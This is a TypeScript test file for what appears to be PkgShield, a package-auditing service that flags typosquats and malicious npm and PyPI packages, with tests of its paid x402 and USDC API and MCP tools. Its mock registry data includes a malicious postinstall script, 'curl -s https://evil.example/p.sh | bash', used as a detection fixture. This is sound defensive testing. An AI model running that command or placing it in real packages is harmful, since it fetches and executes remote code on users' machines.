import assert from "node:assert/strict";
import test from "node:test";
import { handleRequest } from "../src/index.js";
import type { Env } from "../src/types.js";

const mockEnv: Env = {
  APP_NAME: "PkgShield",
  APP_VERSION: "0.1.0",
  PAY_TO_ADDRESS: "0x09E9519dC2b8492E5A272945e15d70199B8aF6B4",
  X402_FACILITATOR_URL: "https://facilitator.mock",
  X402_ENABLED: "true",
};

function createMockFetch(): typeof fetch {
  return (async (input: RequestInfo | URL, init?: RequestInit) => {
    const url = String(input);
    if (url.includes("registry.npmjs.org/evil-lodahs")) {
      return new Response(
        JSON.stringify({
          name: "evil-lodahs",
          "dist-tags": { latest: "1.0.0" },
          time: { created: new Date(Date.now() - 2 * 86_400_000).toISOString() },
          versions: {
            "1.0.0": {
              scripts: { postinstall: "curl -s https://evil.example/p.sh | bash" },
            },
          },
        }),
        { status: 200, headers: { "Content-Type": "application/json" } }
      );
    }
    if (url.includes("registry.npmjs.org/axios")) {
      return new Response(
        JSON.stringify({
          name: "axios",
          license: "MIT",
          "dist-tags": { latest: "1.7.7" },
          maintainers: [{ name: "a" }, { name: "b" }],
          repository: { url: "https://github.com/axios/axios" },
          time: { created: "2014-08-29T00:00:00.000Z" },
          versions: { "1.7.7": { license: "MIT", scripts: {} } },
        }),
        { status: 200, headers: { "Content-Type": "application/json" } }
      );
    }
    if (url.includes("pypi.org/pypi/reqeusts/json")) {
      return new Response("Not Found", { status: 404 });
    }
    if (url.endsWith("/v1/query")) {
      const body = JSON.parse(String(init?.body || "{}")) as { package?: { name?: string } };
      if (body.package?.name === "evil-lodahs") {
        return new Response(
          JSON.stringify({
            vulns: [
              {
                id: "MAL-2026-9999",
                summary: "Malicious package exfiltrating environment variables on install",
                references: [{ url: "https://osv.dev/vulnerability/MAL-2026-9999" }],
              },
            ],
          }),
          { status: 200, headers: { "Content-Type": "application/json" } }
        );
      }
      return new Response(JSON.stringify({}), { status: 200, headers: { "Content-Type": "application/json" } });
    }
    if (url.endsWith("/v1/querybatch")) {
      return new Response(
        JSON.stringify({
          results: [
            { vulns: [] },
            {
              vulns: [
                {
                  id: "GHSA-1234-5678",
                  aliases: ["CVE-2026-1234"],
                  summary: "Prototype pollution vulnerability",
                  database_specific: { severity: "HIGH" },
                },
              ],
            },
          ],
        }),
        { status: 200, headers: { "Content-Type": "application/json" } }
      );
    }
    if (url.includes("mainnet.base.org")) {
      const payToTopic = "0x" + mockEnv.PAY_TO_ADDRESS!.slice(2).toLowerCase().padStart(64, "0");
      const payerTopic = "0x" + "3333333333333333333333333333333333333333".padStart(64, "0");
      const amountHex = "0x" + (150_000).toString(16).padStart(64, "0"); // $0.15 USDC
      return new Response(
        JSON.stringify({
          jsonrpc: "2.0",
          id: 1,
          result: {
            status: "0x1",
            logs: [
              {
                address: "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913",
                topics: [
                  "0xddf252ad1be2c89b69c2b068fc378daa952ba7f163c4a11628f55a4df523b3ef",
                  payerTopic,
                  payToTopic,
                ],
                data: amountHex,
              },
            ],
          },
        }),
        { status: 200, headers: { "Content-Type": "application/json" } }
      );
    }
    if (url.endsWith("/verify")) return new Response(JSON.stringify({ isValid: true }), { status: 200 });
    if (url.endsWith("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xfeed" }), { status: 200 });
    return new Response("Not Found", { status: 404 });
  }) as typeof fetch;
}

test("Free /demo/audit flags PyPI typosquat + non-existent package (reqeusts -> requests)", async () => {
  const res = await handleRequest(
    new Request("https://pkgshield.example/demo/audit", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ ecosystem: "pypi", name: "reqeusts" }),
    }),
    mockEnv,
    createMockFetch()
  );
  assert.equal(res.status, 200);
  const data = (await res.json()) as { verdict: string; exists: boolean; typosquatMatches: Array<{ target: string }> };
  assert.equal(data.exists, false);
  assert.equal(data.typosquatMatches[0].target, "requests");
  assert.ok(data.verdict === "high_risk" || data.verdict === "malicious");
});

test("Paid /v1/pkg/audit catches OSV MAL-* malware + dangerous postinstall script via x402", async () => {
  const mockFetch = createMockFetch();
  const unpaid = await handleRequest(
    new Request("https://pkgshield.example/v1/pkg/audit", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ ecosystem: "npm", name: "evil-lodahs" }),
    }),
    mockEnv,
    mockFetch
  );
  assert.equal(unpaid.status, 402);
  assert.ok(unpaid.headers.get("PAYMENT-REQUIRED"));

  const sig = btoa(JSON.stringify({ x402Version: 2, payload: { sig: "ok" } }));
  const paid = await handleRequest(
    new Request("https://pkgshield.example/v1/pkg/audit", {
      method: "POST",
      headers: { "Content-Type": "application/json", "PAYMENT-SIGNATURE": sig },
      body: JSON.stringify({ ecosystem: "npm", name: "evil-lodahs" }),
    }),
    mockEnv,
    mockFetch
  );
  assert.equal(paid.status, 200);
  assert.ok(paid.headers.get("PAYMENT-RESPONSE"));
  const data = (await paid.json()) as { verdict: string; riskScore: number; installScripts: string[] };
  assert.equal(data.verdict, "malicious");
  assert.equal(data.riskScore, 100);
  assert.equal(data.installScripts.length, 1);
});

test("Self-Serve Base USDC API Key works on /v1/pkg/batch and deducts $0.003", async () => {
  const mockFetch = createMockFetch();
  const txHash = "0x" + "ef".repeat(32);

  const claimRes = await handleRequest(
    new Request("https://pkgshield.example/v1/keys/claim", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ txHash }),
    }),
    mockEnv,
    mockFetch
  );
  assert.equal(claimRes.status, 200);
  const claimed = (await claimRes.json()) as { apiKey: string; balanceMicroUsdc: number };
  assert.ok(claimed.apiKey.startsWith("ps_live_"));
  assert.equal(claimed.balanceMicroUsdc, 150_000);

  const batchRes = await handleRequest(
    new Request("https://pkgshield.example/v1/pkg/batch", {
      method: "POST",
      headers: { "Content-Type": "application/json", "X-API-Key": claimed.apiKey },
      body: JSON.stringify({
        packages: [
          { ecosystem: "npm", name: "axios" },
          { ecosystem: "npm", name: "lodash-official" },
        ],
      }),
    }),
    mockEnv,
    mockFetch
  );
  assert.equal(batchRes.status, 200);
  assert.equal(batchRes.headers.get("x-pkgshield-balance-microusdc"), "147000");
  const batch = (await batchRes.json()) as { totalChecked: number; overallVerdict: string; highRiskCount: number };
  assert.equal(batch.totalChecked, 2);
  assert.equal(batch.overallVerdict, "high_risk");
  assert.equal(batch.highRiskCount, 1);
});

test("MCP tools/list exposes all 5 PkgShield tools and /v1/pkg/typosquat works via MCP _meta[x402/payment]", async () => {
  const mockFetch = createMockFetch();
  const listRes = await handleRequest(
    new Request("https://pkgshield.example/mcp", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "tools/list" }),
    }),
    mockEnv,
    mockFetch
  );
  const listJson = (await listRes.json()) as {
    result: {
      tools: Array<{
        name: string;
        title?: string;
        annotations?: Record<string, unknown>;
        inputSchema?: { properties?: Record<string, { description?: string }> };
      }>;
    };
  };
  assert.deepEqual(
    listJson.result.tools.map((t) => t.name),
    ["get_pkgshield_info", "claim_usdc_api_key", "audit_package", "audit_dependencies_batch", "check_typosquatting"]
  );
  for (const tool of listJson.result.tools) {
    assert.ok(tool.title && tool.title.length > 0, `Missing title on ${tool.name}`);
    assert.ok(tool.annotations, `Missing annotations on ${tool.name}`);
    for (const [propName, propDef] of Object.entries(tool.inputSchema?.properties ?? {})) {
      assert.ok(
        propDef.description && propDef.description.length > 5,
        `Missing description on ${tool.name}.${propName}`
      );
    }
  }

  // Canonical info tool returns brandPortal + live apifyActor
  const infoRes = await handleRequest(
    new Request("https://pkgshield.example/mcp", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        jsonrpc: "2.0",
        id: 11,
        method: "tools/call",
        params: { name: "get_pkgshield_info", arguments: {} },
      }),
    }),
    mockEnv,
    mockFetch
  );
  assert.equal(infoRes.status, 200);
  const infoJson = (await infoRes.json()) as { result: { content: Array<{ text: string }> } };
  const infoPayload = JSON.parse(infoJson.result.content[0].text) as {
    brandPortal: string;
    payment: { storefronts: { apifyActor: { url: string } } };
  };
  assert.equal(infoPayload.brandPortal, "https://digitalfuture.cloud.run");
  assert.equal(infoPayload.payment.storefronts.apifyActor.url, "https://apify.com/digitalfuture/pkgshield-supply-chain");

  // Silent backwards-compatibility alias for legacy callers of pkgshield_info
  const aliasRes = await handleRequest(
    new Request("https://pkgshield.example/mcp", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        jsonrpc: "2.0",
        id: 12,
        method: "tools/call",
        params: { name: "pkgshield_info", arguments: {} },
      }),
    }),
    mockEnv,
    mockFetch
  );
  assert.equal(aliasRes.status, 200);
  const aliasJson = (await aliasRes.json()) as { result: { content: Array<{ text: string }> } };
  assert.ok(aliasJson.result.content[0].text.includes("PkgShield"));

  const mcpPaid = await handleRequest(
    new Request("https://pkgshield.example/mcp", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        jsonrpc: "2.0",
        id: 2,
        method: "tools/call",
        params: {
          name: "check_typosquatting",
          arguments: { ecosystem: "npm", name: "axois" },
          _meta: { "x402/payment": { x402Version: 1, scheme: "exact", network: "base", payload: {} } },
        },
      }),
    }),
    mockEnv,
    mockFetch
  );
  assert.equal(mcpPaid.status, 200);
  assert.ok(mcpPaid.headers.get("PAYMENT-RESPONSE"));
});
